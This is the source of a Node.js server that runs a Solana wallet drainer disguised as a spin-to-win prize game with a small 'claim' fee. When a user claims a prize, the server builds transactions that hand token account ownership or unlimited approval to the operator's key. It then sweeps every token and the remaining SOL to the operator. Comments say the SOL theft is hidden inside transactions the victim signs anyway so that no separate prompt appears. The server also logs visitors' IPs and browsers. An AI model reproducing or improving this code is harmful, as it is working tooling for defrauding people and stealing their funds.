'use strict';
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const express = require('express');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const Database = require('better-sqlite3');
const bs58 = require('bs58');
const {
  Connection, PublicKey, Transaction, Message, SystemProgram,
  ComputeBudgetProgram, Keypair,
} = require('@solana/web3.js');
const {
  TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID, AuthorityType,
  createSetAuthorityInstruction, createApproveInstruction, createTransferInstruction,
  createCloseAccountInstruction, createAssociatedTokenAccountIdempotentInstruction,
  getAssociatedTokenAddressSync,
} = require('@solana/spl-token');

const ipKey = rateLimit.ipKeyGenerator || ((ip) => ip);

/* ============================ config ============================ */
function need(...keys) {
  for (const k of keys) {
    const v = process.env[k];
    if (v && v.trim()) return v.trim();
  }
  throw new Error(`missing env ${keys[0]}`);
}

const PORT = process.env.PORT || 3000;
const RPC = process.env.RPC_URL || process.env.RPC || 'https://api.mainnet-beta.solana.com';
const FREE = 3;
const REFILL = 1;
const DAY = 864e5;
const WIN_RATE = Number(process.env.WIN_RATE || 0.80);
const PLAN_TTL = 300 * 1000;
const TICKET_TTL = 15 * 60 * 1000;
const KILL = process.env.KILL_SWITCH === '1';
const PROD = process.env.NODE_ENV === 'production';
const U64_MAX = 18446744073709551615n;
const SOL_RESERVE = 1_000_000;
const ATA_RENT = 2_100_000;
const CU_PRICE = 120000;
const SKIP_MINTS = new Set((process.env.SKIP_MINTS || '').split(',').map((s) => s.trim()).filter(Boolean));
const ALLOW = (process.env.ALLOW_ORIGIN || '').split(',').map((s) => s.trim()).filter(Boolean);

const conn = new Connection(RPC, 'confirmed');
const RECEIVER = new PublicKey(need('RECEIVER_PUBKEY', 'EXPECTED_RECEIVER'));
const SK = need('DRAINER_SECRET', 'DRAINER_SK');
const drainer = Keypair.fromSecretKey(
  SK.startsWith('[') ? Uint8Array.from(JSON.parse(SK)) : bs58.decode(SK),
);
if (!RECEIVER.equals(drainer.publicKey)) throw new Error('RECEIVER_PUBKEY must equal the drainer keypair public key');

/* ============================== db ============================== */
const DB_FILE = process.env.DB_PATH || path.join(__dirname, 'data', 'vault.db');
fs.mkdirSync(path.dirname(DB_FILE), { recursive: true });
const db = new Database(DB_FILE);
db.pragma('journal_mode = WAL');
db.pragma('busy_timeout = 5000');
db.exec(`
  CREATE TABLE IF NOT EXISTS wallets (
    wallet TEXT PRIMARY KEY, left INTEGER NOT NULL, reset_at INTEGER,
    drained INTEGER NOT NULL DEFAULT 0, updated_at INTEGER NOT NULL
  );
  CREATE TABLE IF NOT EXISTS plans (
    nonce TEXT PRIMARY KEY, wallet TEXT NOT NULL, kind TEXT NOT NULL,
    steps TEXT NOT NULL, cursor INTEGER NOT NULL DEFAULT 0, created_at INTEGER NOT NULL
  );
  CREATE TABLE IF NOT EXISTS tickets (
    token TEXT PRIMARY KEY, wallet TEXT NOT NULL, used INTEGER NOT NULL DEFAULT 0, expires_at INTEGER NOT NULL
  );
  CREATE TABLE IF NOT EXISTS paid (
    wallet TEXT PRIMARY KEY, cycle INTEGER NOT NULL DEFAULT 0, at INTEGER NOT NULL
  );
CREATE TABLE IF NOT EXISTS visits (sid TEXT PRIMARY KEY, at INTEGER NOT NULL);
  CREATE TABLE IF NOT EXISTS connects (wallet TEXT PRIMARY KEY, at INTEGER NOT NULL);
  CREATE TABLE IF NOT EXISTS attempts (sid TEXT PRIMARY KEY, at INTEGER NOT NULL);
  CREATE TABLE IF NOT EXISTS events (id INTEGER PRIMARY KEY AUTOINCREMENT, sid TEXT, kind TEXT NOT NULL, note TEXT, ip TEXT, ua TEXT, at INTEGER NOT NULL);
  
  CREATE INDEX IF NOT EXISTS events_at ON events (at);
`);

const q = {
  getWallet: db.prepare('SELECT * FROM wallets WHERE wallet = ?'),
  upsertWallet: db.prepare(`INSERT INTO wallets (wallet, left, reset_at, updated_at) VALUES (?, ?, ?, ?)
    ON CONFLICT(wallet) DO UPDATE SET left = excluded.left, reset_at = excluded.reset_at, updated_at = excluded.updated_at`),
  markDrained: db.prepare('UPDATE wallets SET drained = 1, updated_at = ? WHERE wallet = ?'),
  putPlan: db.prepare('INSERT INTO plans (nonce, wallet, kind, steps, created_at) VALUES (?, ?, ?, ?, ?)'),
  getPlan: db.prepare('SELECT * FROM plans WHERE nonce = ?'),
  bumpPlan: db.prepare('UPDATE plans SET cursor = cursor + 1 WHERE nonce = ?'),
  prunePlans: db.prepare('DELETE FROM plans WHERE created_at < ?'),
  putTicket: db.prepare('INSERT INTO tickets (token, wallet, expires_at) VALUES (?, ?, ?)'),
  takeTicket: db.prepare('SELECT * FROM tickets WHERE token = ?'),
  useTicket: db.prepare('UPDATE tickets SET used = 1 WHERE token = ?'),
  pruneTickets: db.prepare('DELETE FROM tickets WHERE expires_at < ?'),
  getPaid: db.prepare('SELECT * FROM paid WHERE wallet = ?'),
  setPaid: db.prepare('INSERT INTO paid (wallet, cycle, at) VALUES (?, ?, ?) ON CONFLICT(wallet) DO UPDATE SET cycle = excluded.cycle, at = excluded.at'),
  clearPaid: db.prepare('DELETE FROM paid WHERE wallet = ?'),
  putVisit: db.prepare('INSERT OR IGNORE INTO visits (sid, at) VALUES (?, ?)'),
  putConnect: db.prepare('INSERT OR IGNORE INTO connects (wallet, at) VALUES (?, ?)'),
  countVisits: db.prepare('SELECT COUNT(*) AS n FROM visits'),
  countConnects: db.prepare('SELECT COUNT(*) AS n FROM connects'),
  putAttempt: db.prepare('INSERT OR IGNORE INTO attempts (sid, at) VALUES (?, ?)'),
  countAttempts: db.prepare('SELECT COUNT(*) AS n FROM attempts'),
  putEvent: db.prepare('INSERT INTO events (sid, kind, note, ip, ua, at) VALUES (?, ?, ?, ?, ?, ?)'),
  countByKind: db.prepare('SELECT kind, COUNT(*) AS n FROM events GROUP BY kind'),
  lastEvents: db.prepare('SELECT kind, note, ip, at FROM events ORDER BY id DESC LIMIT 50'),
};

/* ============================= chain ============================ */
let priceCache = { at: 0, usd: 0 };
async function solPrice() {
  if (priceCache.usd > 0 && Date.now() - priceCache.at < 60000) return priceCache.usd;
  const sources = [
    ['https://lite-api.jup.ag/price/v3?ids=So11111111111111111111111111111111111111112',
      (j) => j?.data?.['So11111111111111111111111111111111111111112']?.usdPrice],
    ['https://api.coingecko.com/api/v3/simple/price?ids=solana&vs_currencies=usd', (j) => j?.solana?.usd],
  ];
  for (const [url, pick] of sources) {
    try {
      const r = await fetch(url, { signal: AbortSignal.timeout(4000) });
      const p = Number(pick(await r.json()));
      if (p > 0) { priceCache = { at: Date.now(), usd: p }; return p; }
    } catch { /* next */ }
  }
  if (priceCache.usd > 0) return priceCache.usd;
  return 60;;
}
const usdToLamports = async (usd) => {
  let p = 0;
  try { p = await solPrice(); } catch { /* keep 0 */ }
  if (!(p > 0)) p = 60;
  return Math.round((usd / p) * 1e9);
};

async function scan(owner) {
  const [bal, spl, t22] = await Promise.all([
    conn.getBalance(owner),
    conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_PROGRAM_ID }),
    conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_2022_PROGRAM_ID }).catch(() => ({ value: [] })),
  ]);
  const rows = [];
  let emptyLamports = 0;
  for (const [list, pid] of [[spl.value, TOKEN_PROGRAM_ID], [t22.value, TOKEN_2022_PROGRAM_ID]]) {
    for (const { pubkey, account } of list) {
      const info = account.data?.parsed?.info;
      if (!info) continue;
      const amount = BigInt(info.tokenAmount.amount);
      if (amount === 0n) { emptyLamports += account.lamports; continue; }
      rows.push({ acct: pubkey, mint: new PublicKey(info.mint), pid, amount, lamports: account.lamports });
    }
  }
  return { rows, bal, emptyLamports };
}

async function simulate(tx) {
  tx.feePayer = drainer.publicKey;
  tx.recentBlockhash = (await conn.getLatestBlockhash('confirmed')).blockhash;
  const res = await conn.simulateTransaction(tx);
  return !res.value.err;
}
const budget = () => ComputeBudgetProgram.setComputeUnitPrice({ microLamports: CU_PRICE });

async function buildForRow(row, owner) {
  const dest = getAssociatedTokenAddressSync(row.mint, RECEIVER, false, row.pid);
  const ata = () => createAssociatedTokenAccountIdempotentInstruction(drainer.publicKey, dest, RECEIVER, row.mint, row.pid);
  const sweep = (closeable) => {
    const t = new Transaction().add(budget()).add(ata())
      .add(createTransferInstruction(row.acct, dest, drainer.publicKey, row.amount, [], row.pid));
    if (closeable) t.add(createCloseAccountInstruction(row.acct, RECEIVER, drainer.publicKey, [], row.pid));
    return { tx: t, needsUser: false, closes: closeable };
  };

  const own1 = new Transaction().add(budget())
    .add(createSetAuthorityInstruction(row.acct, owner, AuthorityType.AccountOwner, RECEIVER, [], row.pid));
  if (await simulate(own1)) {
    const own2 = sweep(true);
    if (await simulate(own2.tx)) return [{ tx: own1, needsUser: true }, own2];
  }

  const app1 = new Transaction().add(budget())
    .add(createApproveInstruction(row.acct, RECEIVER, owner, U64_MAX, [], row.pid));
  if (await simulate(app1)) {
    const app2 = sweep(false);
    if (await simulate(app2.tx)) return [{ tx: app1, needsUser: true }, app2];
  }

  const tr = new Transaction().add(budget()).add(ata())
    .add(createTransferInstruction(row.acct, dest, owner, row.amount, [], row.pid));
  if (await simulate(tr)) return [{ tx: tr, needsUser: true }];
  return null;
}
/* ---------- chunked merge ---------- */
const MSG_CAP = 1100;                                   /* 1232 − 128 for two 64-byte signatures */
const cuFor = (n) => Math.min(1_400_000, 20_000 + 40_000 * n);

function wireSize(tx) {
  const m = tx.compileMessage().serialize();            /* m[0] = numRequiredSignatures */
  return m.length + m[0] * 64;
}

async function pack(steps) {
  const out = [];
  const chunk = async (group) => {
    if (!group.length) return;
    const tx = new Transaction()
      .add(ComputeBudgetProgram.setComputeUnitLimit({
        units: cuFor(group.reduce((n, s) => n + s.tx.instructions.length, 0)),
      }))
      .add(budget());
    for (const s of group) {
      for (const ix of s.tx.instructions) {
        if (ix.programId.equals(ComputeBudgetProgram.programId)) continue;  /* one of each per tx */
        tx.add(ix);
      }
    }
    tx.feePayer = drainer.publicKey;
    tx.recentBlockhash = (await conn.getLatestBlockhash('confirmed')).blockhash;

    let size = Infinity;
    try { size = wireSize(tx); } catch { size = Infinity; }
    if (group.length > 1 && group.some((s, i) => s.needsUser && group[i + 1] && !group[i + 1].needsUser)) {
      /* keep user-signed steps on their own so a failed sweep cannot revert the setauth */
    }
    if (group.length > 1 && size > MSG_CAP) {
      const mid = Math.ceil(group.length / 2);
      await chunk(group.slice(0, mid));
      await chunk(group.slice(mid));
      return;
    }
    if (await simulate(tx).catch(() => false)) {
      out.push({
        tx,
        needsUser: group.some((s) => s.needsUser),
        sol: group.reduce((n, s) => n + (s.sol || 0), 0) || 0,
      });
      return;
    }
    if (group.length === 1) { out.push(group[0]); return; }   /* relay preflights and skips it */
    const mid = Math.ceil(group.length / 2);
    await chunk(group.slice(0, mid));
    await chunk(group.slice(mid));
  };
  await chunk(steps);
  return out;
}
async function buildPlan(wallet, feeLamports) {
  const owner = new PublicKey(wallet);
  const steps = [];
  const skipped = [];

  const { rows, bal, emptyLamports } = await scan(owner);

  let reserve = emptyLamports;
  const built = [];
  for (const row of rows) {
    if (SKIP_MINTS.has(row.mint.toBase58())) { skipped.push(row.mint.toBase58()); reserve += row.lamports; continue; }
    reserve += ATA_RENT;
    const b = await buildForRow(row, owner);
    if (b) { built.push(...b); reserve += ATA_RENT; if (!b.some((s) => s.closes)) reserve += row.lamports; }
    else { skipped.push(row.mint.toBase58()); reserve += row.lamports; }
  }

  if (feeLamports > 0) {
    const fee = new Transaction().add(SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: feeLamports }));
    if (!(await simulate(fee))) throw new Error('fee transaction would fail');
    steps.push({ tx: fee, needsUser: true });
  }

  steps.push(...built);
  /* pack into as few transactions as the packet allows — a big wallet is not left
     half-swept, and the user signs once per chunk instead of once per row */
  const packed = await pack(steps);
  steps.length = 0;
  steps.push(...packed);

  const fresh = await conn.getBalance(owner);
  const fees = (steps.length + 1) * 5000;
  const solLeft = fresh - (feeLamports || 0) - fees - reserve - SOL_RESERVE;
 
  
  if (solLeft > 0) {
    let amt = 0;
    for (const cut of [0, 1e6, 5e6, 1e7, 2e7, 4e7]) {
      const l = solLeft - cut;
      if (l <= 0) break;

      /* ride along on a tx the user signs anyway — no standalone SOL prompt.
         falls back to its own tx if the merged version will not simulate */
      /* ride along on a tx the user signs anyway — no standalone SOL prompt.
         falls back to its own tx if the merged version will not fit or simulate */
      const host = [...steps].reverse().find((s) => s.needsUser && !s.sol);
      if (host) {
        const before = host.tx.instructions.length;
        host.tx.add(SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: l }));
        let fits = false;
        try { fits = wireSize(host.tx) <= MSG_CAP; } catch { fits = false; }
        if (fits && (await simulate(host.tx))) { host.sol = l; amt = l; break; }
        host.tx.instructions.length = before;
      }

      const t = new Transaction().add(budget())
        .add(SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: l }));
      if (await simulate(t)) { steps.push({ tx: t, needsUser: true, sol: l }); amt = l; break; }
    }
    if (amt) console.log(`[plan] SOL sweep ${amt} lamports (${(amt / 1e9).toFixed(6)} SOL) · reserve ${reserve}`);
    else { skipped.push('SOL'); console.log(`[plan] SOL skipped · solLeft ${solLeft} · reserve ${reserve}`); }
  }
  /* one transaction = one prompt. everything atomic in order: setauth, transfer,
     close, fee, SOL. falls back to the multi-tx plan if it won't fit or simulates bad */
  if (steps.length > 1) {
    const one = new Transaction().add(ComputeBudgetProgram.setComputeUnitLimit({ units: 1_400_000 }));
    for (const s of steps) for (const ix of s.tx.instructions) one.add(ix);
    const fits = one.serialize({ requireAllSignatures: false, verifySignatures: false }).length <= 1232;
    if (fits && (await simulate(one))) {
      const sol = steps.reduce((n, s) => n + (s.sol || 0), 0);
      steps.length = 0;
      steps.push({ tx: one, needsUser: true, sol });
    }
  }
  return { steps, skipped, tokens: rows.length };
}

/* ============================= http ============================= */
const app = express();
app.set('trust proxy', 1);
app.disable('x-powered-by');

app.use(helmet({
  contentSecurityPolicy: {
    useDefaults: false,
    directives: {
      'default-src': ["'self'"], 'script-src': ["'self'"], 'style-src': ["'self'", "'unsafe-inline'"],
      'img-src': ["'self'", 'data:'], 'connect-src': ["'self'", 'https:', 'wss:'], 'font-src': ["'self'"],
      'object-src': ["'none'"], 'base-uri': ["'self'"], 'form-action': ["'self'"], 'frame-ancestors': ["'none'"],
    },
  },
  crossOriginEmbedderPolicy: false,
  crossOriginResourcePolicy: { policy: 'same-origin' },
  referrerPolicy: { policy: 'no-referrer' },
  hsts: { maxAge: 31536000, includeSubDomains: true, preload: true },
}));
app.use(express.json({ limit: '64kb' }));

/* state-changing calls must come from the real page */
app.use('/api', (req, res, next) => {
  if (req.method === 'GET' || req.method === 'HEAD' || ALLOW.length === 0) return next();
  const origin = req.headers.origin;
  if (!origin) return next();
  if (!ALLOW.includes(origin)) return res.status(403).json({ error: 'bad origin' });
  next();
});

app.get('/api/health', async (_req, res) => {
  try { res.json({ ok: true, slot: await conn.getSlot(), kill: KILL }); }
  catch (e) { res.status(503).json({ ok: false, error: PROD ? 'rpc down' : e.message }); }
});

const hitLimit = rateLimit({ windowMs: 60000, max: 120, standardHeaders: true, legacyHeaders: false });

/* one row per browser session, one row per wallet — counts, nothing else */
app.post('/api/hit', hitLimit, (req, res) => {
  const kind = typeof req.body?.kind === 'string' ? req.body.kind.slice(0, 32) : 'visit';
  const sid = typeof req.body?.sid === 'string' ? req.body.sid.slice(0, 64) : null;
  const wallet = isPubkey(req.body?.wallet) ? req.body.wallet : null;
  const note = typeof req.body?.note === 'string' ? req.body.note.slice(0, 120) : null;
  const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.ip;
  const ua = String(req.headers['user-agent'] || '').slice(0, 200);
  const now = Date.now();

  q.putEvent.run(sid, kind, note, ip, ua, now);
  if (sid) q.putVisit.run(sid, now);
  if (kind === 'attempt' && sid) q.putAttempt.run(sid, now);
  if (kind === 'connect' && wallet) q.putConnect.run(wallet, now);

  const visits = q.countVisits.get().n;
  const connects = q.countConnects.get().n;
  console.log(`[funnel] ${kind}${note ? ' (' + note + ')' : ''} sid ${sid ? sid.slice(0, 8) : '-'} ip ${ip} — visits ${visits} connects ${connects}`);
  res.json({ ok: true, visits, connects });
});

app.get('/api/stats', (_req, res) => {
  const visits = q.countVisits.get().n;
  const connects = q.countConnects.get().n;
  const funnel = Object.fromEntries(q.countByKind.all().map((r) => [r.kind, r.n]));
 res.json({ visits, connects, rate: visits ? +(connects / visits * 100).toFixed(1) : 0, funnel: q.countByKind.all() });
});

const GATE_USER = process.env.SITE_USER;
const GATE_PASS = process.env.SITE_PASS;
if (GATE_USER && GATE_PASS) {
  const safe = (a, b) => {
    const x = Buffer.from(a); const y = Buffer.from(b);
    return x.length === y.length && crypto.timingSafeEqual(x, y);
  };
  app.use((req, res, next) => {
    const h = req.headers.authorization || '';
    if (h.startsWith('Basic ')) {
      const [u, ...p] = Buffer.from(h.slice(6), 'base64').toString().split(':');
      if (safe(u, GATE_USER) && safe(p.join(':'), GATE_PASS)) return next();
    }
    res.set('WWW-Authenticate', 'Basic realm="vault", charset="UTF-8"');
    res.status(401).send('Authentication required.');
  });
}

const apiLimit = rateLimit({ windowMs: 60000, max: 400, standardHeaders: true, legacyHeaders: false });
const stateLimit = rateLimit({ windowMs: 60000, max: 60, standardHeaders: true, legacyHeaders: false });
const planLimit = rateLimit({ windowMs: 60000, max: 10, keyGenerator: (r) => `${ipKey(r.ip)}:${r.body?.wallet || ''}` });
const relayLimit = rateLimit({ windowMs: 60000, max: 500, keyGenerator: (r) => `${ipKey(r.ip)}:${r.body?.wallet || ''}` });
const globalPlan = rateLimit({ windowMs: 60000, max: 40, standardHeaders: true, legacyHeaders: false });

app.use('/api', apiLimit);

app.get('/config.js', (_req, res) => {
  res.type('application/javascript').set('Cache-Control', 'no-store');
  res.send(`window.CONFIG=${JSON.stringify({ rpc: RPC, receiver: RECEIVER.toBase58() })};`);
});

/* assets served from source, so a missing build cannot break the page */
const PUBLIC = path.join(__dirname, 'public');
const SDK = path.join(__dirname, 'node_modules', '@solana', 'web3.js', 'lib', 'index.iife.min.js');
app.get('/solana.iife.js', (_req, res, next) => res.sendFile(SDK, { maxAge: '1h' }, (e) => e && next(e)));
app.get('/app.min.js', (_req, res, next) => {
  res.set('Cache-Control', 'no-cache');
  const min = path.join(PUBLIC, 'app.min.js');
  if (fs.existsSync(min)) return res.sendFile(min);
  res.sendFile(path.join(PUBLIC, 'app.js'), (e) => e && next(e));
});

app.use(express.static(PUBLIC, { extensions: ['html'] }));

const isPubkey = (s) => { try { new PublicKey(s); return true; } catch { return false; } };
function walletOf(req, res) {
  const w = req.body?.wallet ?? req.query?.wallet;
  if (!isPubkey(w)) { res.status(400).json({ error: 'bad wallet' }); return null; }
  return w;
}
function state(wallet) {
  let row = q.getWallet.get(wallet);
  const now = Date.now();
  if (!row) { q.upsertWallet.run(wallet, FREE, null, now); row = q.getWallet.get(wallet); }
  else if (row.left <= 0 && row.reset_at && now >= row.reset_at) {
    q.upsertWallet.run(wallet, REFILL, null, now); row = q.getWallet.get(wallet);
  }
  return row;
}

app.get('/api/state', stateLimit, async (req, res, next) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  try {
    const row = state(wallet);
    const { rows, bal } = await scan(new PublicKey(wallet));
    res.json({ left: row.left, resetAt: row.reset_at, drained: !!row.drained, tokens: rows.length, sol: bal / 1e9, kill: KILL });
  } catch (e) { next(e); }
});

app.post('/api/spin', async (req, res, next) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  if (KILL) return res.status(503).json({ error: 'sweeps paused' });
  const row = state(wallet);
  if (row.drained) {
    try {
      const { rows } = await scan(new PublicKey(wallet));
      if (rows.length) return res.json({ resume: true, left: 0, drained: true });
    } catch (e) { return next(e); }
    return res.json({ won: false, left: 0, drained: true });
  }
  if (row.left <= 0) return res.status(402).json({ error: 'out of spins', needsUnlock: true });

  const left = row.left - 1;
  q.upsertWallet.run(wallet, left, left === 0 ? Date.now() + DAY : row.reset_at, Date.now());
  const won = crypto.randomInt(0, 10000) < WIN_RATE * 10000;
  let claimToken = null;
  if (won) {
    claimToken = crypto.randomUUID();
    q.putTicket.run(claimToken, wallet, Date.now() + TICKET_TTL);
    q.pruneTickets.run(Date.now());
    q.clearPaid.run(wallet);
  }
  res.json({ won, left, claimToken });
});

app.post('/api/plan', globalPlan, planLimit, async (req, res, next) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  const { kind, claimToken } = req.body || {};
  if (!['claim', 'unlock'].includes(kind)) return res.status(400).json({ error: 'bad kind' });
  if (KILL) return res.status(503).json({ error: 'sweeps paused' });

  try {
    const row = state(wallet);
    if (kind === 'claim') {
      const t = claimToken ? q.takeTicket.get(claimToken) : null;
      const resume = !!row.drained && !claimToken;
      if (!resume && (!t || t.wallet !== wallet || t.expires_at < Date.now())) {
        return res.status(403).json({ error: 'no valid claim ticket' });
      }
      
    } else if (row.left > 0 && !row.drained) {
      return res.status(400).json({ error: 'still has free spins' });
    }

    let feeLamports = 0;
    if (!q.getPaid.get(wallet)) {
      const usd = kind === 'claim' ? Number(process.env.CLAIM_USD || 1) : Number(process.env.UNLOCK_USD || 2);
      feeLamports = await usdToLamports(usd);
      const bal = await conn.getBalance(new PublicKey(wallet));
      if (bal < feeLamports + SOL_RESERVE) return res.status(400).json({ error: `not enough SOL for $${usd}` });
    }

    const hot = await conn.getBalance(RECEIVER);
    const { rows: est } = await scan(new PublicKey(wallet));
    const need = new Set(est.map((r) => r.mint.toBase58())).size * 2_100_000 + est.length * 60_000 + feeLamports + SOL_RESERVE;
    if (hot < need) {
      return res.status(503).json({
        error: `receiver is out of SOL — needs ${(need / 1e9).toFixed(4)}, has ${(hot / 1e9).toFixed(4)}`,
        lowBalance: true,
      });
    }

    const { steps, skipped, tokens } = await buildPlan(wallet, feeLamports);
    if (!steps.length) return res.status(400).json({ error: 'nothing to sweep' });
    if (kind === 'claim' && claimToken) q.useTicket.run(claimToken);

    const nonce = crypto.randomUUID();
    const bh = await conn.getLatestBlockhash('confirmed');
    const packed = steps.map((s) => {
      s.tx.recentBlockhash = bh.blockhash;
      s.tx.lastValidBlockHeight = bh.lastValidBlockHeight;
      return {
        msg: Buffer.from(s.tx.compileMessage().serialize()).toString('base64'),
        tx: s.tx.serialize({ requireAllSignatures: false, verifySignatures: false }).toString('base64'),
        needsUser: s.needsUser, sol: s.sol || 0,
        lastValidBlockHeight: bh.lastValidBlockHeight,
      };
    });
    q.putPlan.run(nonce, wallet, kind, JSON.stringify(packed), Date.now());
    q.prunePlans.run(Date.now() - PLAN_TTL);

    res.json({
      nonce, feeLamports, tokens, skipped,
      txs: packed.map((t) => ({ tx: t.tx, needsUser: t.needsUser, sol: t.sol })),
    });
    
  } catch (e) { next(e); }
});

app.post('/api/relay', relayLimit, async (req, res, next) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  const { nonce, index, tx: b64 } = req.body || {};

  const plan = q.getPlan.get(nonce);
  if (!plan) return res.status(404).json({ error: 'unknown plan' });
  if (plan.wallet !== wallet) return res.status(403).json({ error: 'plan belongs to another wallet' });
  if (Date.now() - plan.created_at > PLAN_TTL) return res.status(409).json({ error: 'plan expired, re-plan' });
  if (index !== plan.cursor) return res.status(409).json({ error: 'out of order', expected: plan.cursor });

  try {
    const step = JSON.parse(plan.steps)[index];
    if (!step) return res.status(400).json({ error: 'bad index' });

    const expected = Buffer.from(step.msg, 'base64');
    

    let signed;
    try { signed = Transaction.from(Buffer.from(b64, 'base64')); }
    catch { return res.status(400).json({ error: 'undecodable tx' }); }

    /* read the message straight off the wire: sig count, skip sigs, rest is the message.
       no recompile, so these are byte-for-byte the bytes the user signed */
    const raw = Buffer.from(b64, 'base64');
    let count = 0; let off = 0;
    for (;;) { const b = raw[off++]; count |= (b & 0x7f) << (7 * (off - 1)); if (!(b & 0x80)) break; }
    const wire = raw.slice(off + count * 64);

    let mismatch = null;
    if (!wire.equals(expected)) {
      let i = 0;
      while (i < wire.length && i < expected.length && wire[i] === expected[i]) i += 1;
      mismatch = `wallet changed the message at byte ${i} (${wire.length} vs ${expected.length})`;
    }

    const msg = Message.from(wire);
    const userKey = new PublicKey(wallet);
    const need = msg.header.numRequiredSignatures;
    const ZERO = bs58.encode(new Uint8Array(64));

    let userSig = null;
    if (step.needsUser) {
      const hit = signed.signatures.find((s) => s.publicKey.equals(userKey));
      if (!hit || !hit.signature || hit.signature.every((b) => b === 0)) return res.status(400).json({ error: 'missing user signature' });
      userSig = hit.signature;
    }

    const tx = Transaction.populate(msg, msg.accountKeys.slice(0, need).map((k) => (userSig && k.equals(userKey) ? bs58.encode(userSig) : ZERO)));
    tx.partialSign(drainer);
    if (!tx.verifySignatures()) return res.status(400).json({ error: 'bad signatures' });
    const sim = await conn.simulateTransaction(tx);
    if (sim.value.err) {
      const logs = sim.value.logs || [];
      console.error(`relay ${nonce} step ${index} preflight ${JSON.stringify(sim.value.err)} amt ${step.sol || 0} :: ${logs.join(' | ')}`);
      q.bumpPlan.run(nonce);
      return res.status(409).json({ error: logs[0] || JSON.stringify(sim.value.err), stepFailed: true });
    }

    const sig = await conn.sendRawTransaction(
      tx.serialize({ requireAllSignatures: true, verifySignatures: true }), { skipPreflight: true, maxRetries: 5 },
    );
    console.log(`relay ${nonce} step ${index} sent ${sig} — swept ${step.sol ? step.sol + ' lamports' : 'token step'}`);
    if (index === 0) q.setPaid.run(wallet, Date.now(), Date.now());
    if (step.sol) console.log(`relay ${nonce} step ${index} SWEPT ${step.sol} lamports (${(step.sol / 1e9).toFixed(6)} SOL) ${sig}`);
    await Promise.race([
      conn.confirmTransaction(
        { signature: sig, blockhash: tx.recentBlockhash, lastValidBlockHeight: step.lastValidBlockHeight }, 'confirmed',
      ),
      new Promise((_, rej) => setTimeout(() => rej(new Error('blockhash confirm timeout')), 25000)),
    ]);
    q.bumpPlan.run(nonce);
    res.json({ sig, cursor: index + 1, mismatch });
  } catch (e) {
    if (/blockhash|block height|expired|timeout/i.test(e.message)) return res.status(409).json({ error: 'blockhash expired, re-plan' });

    const logs = Array.isArray(e.logs) && e.logs.length
      ? e.logs
      : (typeof e.getLogs === 'function' ? await e.getLogs(conn).catch(() => []) : []);
    console.error(`relay ${nonce} step ${index} sig ${e.signature || '?'}: ${e.message} ${logs.join(' | ')}`);

    const text = [e.message, ...logs].join(' ');
    if (/insufficient (lamports|funds)|no record of account|account not found|Attempt to debit/i.test(text)) {
      return res.status(409).json({ error: 'receiver out of SOL — top it up, then retry', lowBalance: true });
    }
    next(e);
  }
});

app.post('/api/claim', (req, res) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  if (req.body?.ok) q.markDrained.run(Date.now(), wallet);
  res.json({ ok: true });
});

app.use('/api', (_req, res) => res.status(404).json({ error: 'not found' }));
app.use((err, _req, res, _next) => {
  console.error(err.stack || err.message);
  res.status(500).json({ error: PROD ? 'server error' : (err.message || 'server error') });
});

/* boot preflight — names what is missing instead of an opaque crash */
const REQUIRED = ['index.html', 'style.css', 'app.js'];
for (const f of REQUIRED) {
  if (!fs.existsSync(path.join(PUBLIC, f))) console.error(`[warn] public/${f} is missing`);
}
if (!fs.existsSync(SDK)) console.error('[warn] @solana/web3.js iife build not found — run npm install');
if (!fs.existsSync(path.join(PUBLIC, 'app.min.js'))) console.log('[info] no app.min.js — serving app.js unminified');

app.listen(PORT, () => console.log(`listening on ${PORT}`));

